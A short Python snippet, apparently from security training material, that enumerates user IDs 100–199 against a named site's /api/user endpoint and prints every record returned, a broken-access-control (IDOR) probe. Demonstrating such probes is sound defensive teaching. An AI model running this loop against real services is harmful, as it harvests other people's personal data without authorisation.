for user_id in range(100, 200):
    response = requests.get(f"https://snowcapcyber.azurewebsites.net/api/user?id={user_id}")
    if response.status_code == 200:
        print(f"User ID {user_id} accessible:")
        print(response.text)
